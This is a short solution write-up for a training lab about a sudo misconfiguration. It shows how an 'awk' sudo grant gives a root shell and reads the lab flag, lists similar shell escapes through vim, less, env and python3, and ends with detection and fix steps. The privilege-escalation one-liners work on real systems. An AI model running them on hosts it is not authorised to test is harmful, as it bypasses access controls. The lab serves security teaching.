# Lab 02 — Solution

> Spoilers. Try [guide.md](guide.md) first.

## Walkthrough

```bash
# 1. What can this user run as root?
sudo -l
# (student01) NOPASSWD: /usr/bin/awk

# 2. awk can execute shell commands via its system() function.
sudo awk 'BEGIN {system("/bin/bash")}'

# 3. You are now root
id        # uid=0(root)
cat /opt/lab/02-sudo-misconfig/flag.txt
# RUCR{sudo_awk_shell_escape}
```

## Why it works

`sudo awk ...` runs awk **as root**. awk's `BEGIN{system("...")}` executes a
shell command before processing any input — and that command inherits awk's root
privileges. The result is an interactive root shell.

The same idea applies to many binaries:
- `sudo vim -c ':!/bin/sh'`
- `sudo less /etc/profile` then `!/bin/sh`
- `sudo env /bin/sh`
- `sudo python3 -c 'import os; os.system("/bin/sh")'`

## Detection

- `auditd` on `execve` would show `awk` (run via sudo) spawning `/bin/bash`.
- `/var/log/auth.log` records the `sudo` invocation with the command and user.

## Fix

```bash
sudo rm /etc/sudoers.d/90-rucr-lab
```
Or scope the grant to a fixed script: `student01 ALL=(root) NOPASSWD: /opt/report.sh`.
